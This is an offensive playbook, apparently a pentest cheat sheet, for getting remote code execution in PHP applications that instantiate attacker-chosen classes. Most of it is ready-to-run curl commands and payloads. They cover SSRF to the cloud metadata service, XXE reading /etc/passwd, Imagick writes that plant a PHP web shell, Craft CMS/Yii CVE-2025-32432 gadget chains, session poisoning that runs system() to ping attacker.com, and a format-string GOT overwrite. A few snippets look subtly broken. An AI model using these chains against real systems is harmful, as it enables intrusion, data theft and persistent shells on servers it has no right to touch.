# PHP — RCE via Arbitrary Object Creation (`new $_GET["a"]`)

## Operator Preconditions

| Requirement | Detail |
|---|---|
| Sink | Code path reaching `new $a($b)` with `$a`/`$b` from request data (GET/POST/JSON), or a Yii `as`/`__class` config sink |
| PHP version | Varies per technique — see each section; PHP 8 removed legacy same-name constructors, `__autoload`, and automatic Phar metadata deserialization |
| Extensions | `imagick`, `pdo_sqlite`/`pdo_*`, `soap`, `SimpleXML` (all `get_declared_classes()`-visible) |
| Config | `allow_url_fopen=On` for HTTP/FTP wrappers; `phar.readonly` unrelated to deserialization; `disable_functions` should be checked for `system`, `exec`, `passthru`, `proc_open`, `mail` |
| Access | Any authenticated session or pre-auth route that stores request data in the session file |

Baseline checks before committing to a chain:

```bash
curl -s 'http://target/?a=Exception&b=id' -i
php -v
php -m```

---

## Custom Class Constructor Injection

**When to use:** A class in the application defines a constructor that passes an argument to a dangerous sink (`system`, `exec`, `file_put_contents`, `eval`).

1. Confirm the sink by instantiating a harmless built-in first:
   ```bash
   curl -s 'http://target/?a=Exception&b=id' -i
   ```
2. Enumerate candidate class names from the codebase; look for `function __construct`.
3. Deliver the payload:
   ```bash
   curl -s --get 'http://target/' --data-urlencode 'a=App' --data-urlencode 'b=uname -a'
   ```
4. Verify output in the response body or via a callback (`ping`, DNS, HTTP).

Payload shape the sink expects:

```php
class App {
    function __construct ($cmd) {
        system($cmd);
    }
}
```

---

## Legacy Same-Name Constructor (PHP 5 / PHP 7 only)

**When to use:** Target runs PHP 7.x or earlier and the class uses `function App2($cmd)` instead of `__construct`.

- PHP 7: deprecated but still invoked as a constructor.
- PHP 8: **not** a constructor — this branch is dead there.

```bash
curl -s --get 'http://target/' --data-urlencode 'a=App2' --data-urlencode 'b=id'
```

---

## Autoloader Abuse

**When to use:** No directly reachable gadget class exists, but the app registers an autoloader that `include`s a path built from the class name (or a caller-controlled filename).

1. Discover the autoloader: source review, or trigger an error with a bogus class name to see the include path.
2. Point the class name at an attacker-controlled file (upload, session file, log) or traverse out of the include directory.
3. Legacy `__autoload` exists only on PHP < 7.2 (deprecated) and is **removed in PHP 8.0**.

```php
spl_autoload_register(function ($class_name) {
    include './../classes/' . $class_name . '.php';
});

function __autoload($class_name) {
    include $class_name . '.php';
}
```

```bash
curl -s --get 'http://target/' --data-urlencode 'a=../../../../tmp/shell' --data-urlencode 'b='
```

---

## Built-In Class Enumeration and Constructor Survey

**When to use:** No custom class is reachable and no autoloader is usable.

1. List declared classes:
   ```bash
   curl -s 'http://target/?a=Exception' -i
   ```
2. Locally, dump constructors via reflection to pick gadgets:
   ```bash
   php -r '$c=get_declared_classes(); foreach($c as $x){$r=new ReflectionClass($x); if($r->getConstructor()) print $x." ".$r->getConstructor()."\n";}'
   ```
3. Probe100–200 built-ins per version/extension set; priority: `SplFileObject`, `PDO`, `SoapClient`, `SimpleXMLElement`, `Imagick`, `ZipArchive`, `SplFileInfo`, `DirectoryIterator`, `GlobIterator`.
4. Note that `get_declared_classes()` count depends on PHP version and loaded extensions.

---

## SplFileObject SSRF

**When to use:** Target exposes `new $class($arg)` and you need to reach internal hosts or metadata endpoints.

- Requires the stream wrapper to be enabled; HTTP/FTP wrappers require `allow_url_fopen=On`.

```bash
curl -s --get 'http://target/' --data-urlencode 'a=SplFileObject' --data-urlencode 'b=http://169.254.169.254/latest/meta-data/'
```

---

## Phar Metadata Deserialization (SSRF/File-Read → Object Injection)

**When to use:** You control a file on disk (upload, session, log) and can pass a `phar://` path to a filesystem function reached via the object constructor.

- PHP < 8.0: filesystem operations on `phar://` automatically unserialize Phar metadata → SSRF/file ops become object injection.
- PHP >= 8.0: automatic metadata unserialization is gone; you need an explicit `Phar::getMetadata()` path or another gadget.

```php
new Phar('/tmp/upload.jpg');
Phar::getMetadata($phar);
```

```bash
curl -s --get 'http://target/' --data-urlencode 'a=Phar' --data-urlencode 'b=/tmp/upload.jpg'
```

---

## PDO DSN Constructor

**When to use:** Need file creation/writes via a DSN, or DB-side file primitives.

```bash
curl -s --get 'http://target/' --data-urlencode 'a=PDO' --data-urlencode 'b=sqlite:/tmp/test.txt'
```

```bash
curl -s --get 'http://target/' --data-urlencode 'a=PDO' --data-urlencode 'b=mysql:host=127.0.0.1;dbname=app'
```

---

## SoapClient / SimpleXMLElement XXE

**When to use:** Target runs PHP ≤ 5.3.22 or ≤ 5.4.12 with a vulnerable libxml2 — legacy only.

- `SoapClient` triggers XXE on `__call`/`__doRequest`; `SimpleXMLElement` triggers it via the constructor data.

```bash
curl -s --get 'http://target/' --data-urlencode 'a=SimpleXMLElement' \
  --data-urlencode 'b=<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>'
```

```bash
curl -s --get 'http://target/' --data-urlencode 'a=SoapClient' \
  --data-urlencode 'b=http://127.0.0.1/x' \
  --data-urlencode 'c=<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>'
```

---

## Imagick — VID Parser Arbitrary File Write

**When to use:** `imagick` extension loaded and the sink accepts a class name of `Imagick` (or a class whose constructor triggers Imagick).

- The VID parser (`vid:`/`msl:`) can write content to any filesystem path → drop a `.php` shell into a web-accessible directory.

```bash
curl -s --get 'http://target/' --data-urlencode 'a=Imagick' \
  --data-urlencode 'b=vid:msl:/tmp/php.jpg' \
  --data-urlencode 'c=/var/www/html/public/shell.php'
```

Verify write:

```bash
curl -s 'http://target/shell.php?cmd=id'
```

---

## Imagick — VID Parser + File Upload

**When to use:** Need a remote file in the Imagick chain without a direct write to the web root.

1. Upload a file containing your payload; PHP stores it as `/tmp/phpXXXXXX`.
2. The `msl:` protocol honors wildcards in paths, so the temporary upload can be moved to a chosen location.

```bash
curl -s -F 'file=@shell.txt' 'http://target/upload'
curl -s --get 'http://target/' --data-urlencode 'a=Imagick' \
  --data-urlencode 'b=vid:msl:/tmp/php*' \
  --data-urlencode 'c=/var/www/html/public/shell.php'
```

---

## Imagick — PHP Crash + Temp-File Brute Force

**When to use:** Target runs an outdated ImageMagick where a crafted upload crashes PHP before the temp file is deleted.

1. Upload repeatedly; each attempt leaves `/tmp/phpXXXXXX` behind on crash.
2. Brute-force the 6-character suffix while triggering Imagick on the guess.
3. Only effective on outdated ImageMagick builds — check the version first.

```bash
for c in {a..z}{a..z}{a..z}{a..z}{a..z}{a..z}; do
  curl -s --get 'http://target/' --data-urlencode 'a=Imagick' --data-urlencode "b=vid:msl:/tmp/php$c" -o /dev/null
done
```

---

## Yii / Craft CMS Config-Array Object Creation

**When to use:** Craft CMS or a Yii 2 app where a request array reaches a Yii constructor or `Yii::createObject()`-style sink, including `as` behavior attachment.

1. Target Craft CMS CVE-2025-32432 (Yii 2 before 2.0.52) or the general Yii behavior/config pattern.
2. `as` attaches a behavior, so nested arrays are parsed as object configs.
3. In vulnerable Yii 2 < 2.0.52, `__class` can take precedence over the validated `class` — checking only `class` is bypassable.
4. Probe with a harmless callback method first:

```bash
curl -s -X POST 'http://target/' -H 'Content-Type: application/json' --data '{
"as session": {
"class": "safe\\ExpectedBehavior",
"__class": "GuzzleHttp\\Psr7\\FnStream",
"__construct()": [[]],
"_fn_close": "phpinfo"
}
}'
```

5. Confirmation: `phpinfo()` runs when the object is closed/destroyed → arbitrary Yii class instantiation with callable control, no full RCE chain required.

---

## yii\rbac\PhpManager File-Evaluation Gadget

**When to use:** The config-array sink above is confirmed and you can instantiate an arbitrary Yii class.

1. `yii\rbac\PhpManager` expects `itemFile` to point to a PHP script containing authorization items — the file is evaluated.
2. Point `itemFile` at a readable, attacker-influenced PHP file (session file, error log, upload).

```bash
curl -s -X POST 'http://target/' -H 'Content-Type: application/json' --data '{
"as exploit": {
"class": "safe\\ExpectedBehavior",
"__class": "yii\\rbac\\PhpManager",
"__construct()": [{
"itemFile": "/var/lib/php/sessions/sess_"
}]
}
}'
```

Useful file sources:

| Source | Path pattern |
|---|---|
| File-backed PHP sessions | `/var/lib/php/sessions/sess_<sid>` |
| Web/PHP error logs | `/var/log/apache2/error.log`, `/var/log/php/error.log` |
| Uploaded / predictable temp files | `/tmp/phpXXXXXX`, `/tmp/upload*` |

---

## Pre-Auth Session Poisoning for File Evaluation

**When to use:** The PhpManager gadget needs a PHP file whose content you control but whose path you cannot guess.

1. Hit a protected route before login — frameworks remember the full requested URL in the session for post-auth redirect.
2. Poison that same session with PHP syntax in the URL/query string; if the value is copied verbatim into a file-backed session, it becomes a code container.
3. Obtain or create a valid session ID, and reuse **that exact ID** when triggering the gadget — a different session loads the wrong file.
4. Verify via side channel (the endpoint may return 500 after execution):

```bash
curl -s -c cookies.txt 'http://target/protected?x=%3C%3F%3Dsystem(%22ping%20-c%201%20attacker.com%22)%3F%3E' -i
curl -s -b cookies.txt -X POST 'http://target/' -H 'Content-Type: application/json' --data '{
"as exploit": {
"class": "safe\\ExpectedBehavior",
"__class": "yii\\rbac\\PhpManager",
"__construct()": [{"itemFile": "/var/lib/php/sessions/sess_'"$(awk '/PHPSESSID/{print $7}' cookies.txt)"'"}]
}
}'
```

---

## Format-String in Class-Name Resolution (PHP 7.0.0 only)

**When to use:** Target runs exactly PHP 7.0.0 and arbitrary class instantiation exists. Fixed in every later release.

- Root cause: during the Throwable refactor, PHP 7.0.0 treated the class name as a printf format string during resolution (Bug #71105).

1. Confirm the version:
   ```bash
   curl -s 'http://target/' | grep -i 'PHP/'
   ```
2. Leak stack pointers:
   ```bash
   curl -s "http://host/index.php?model=%p-%p-%p"
   # Fatal error includes resolved string with leaked pointers
   ```
3. Use positional parameters and width specifiers to set an exact byte count, then `%n` to write that value to a stack-reachable address (GOT slot such as `free` on ELF builds).
4. Partially overwrite the target to `system`.
5. Trigger the hijacked function with a class name containing a shell pipe to reach `system("id")`.

Typical payload shape:

```
model=%p-%p-%p-%p-%p-%p-%.<WIDTH>d%$n
```

Severity: critical if arbitrary class instantiation exists; no effect on 7.0.1+.

---

## Fast Triage Checklist

| Observation | Next technique |
|---|---|
| Fatal error "Class X not found" but include path shown | Autoloader abuse |
| `new $a($b)` reaches `system`/`exec` in source | Custom class constructor / legacy constructor |
| Class list is only built-ins | Built-in enumeration → SplFileObject / PDO / Imagick |
| `phar://` accepted by a filesystem call on PHP 7.x | Phar metadata deserialization |
| Yii `as`/`__class` accepted in a POST body | Yii config-array → PhpManager gadget |
| PHP version string ends in `7.0.0` | Format-string class-name bug |
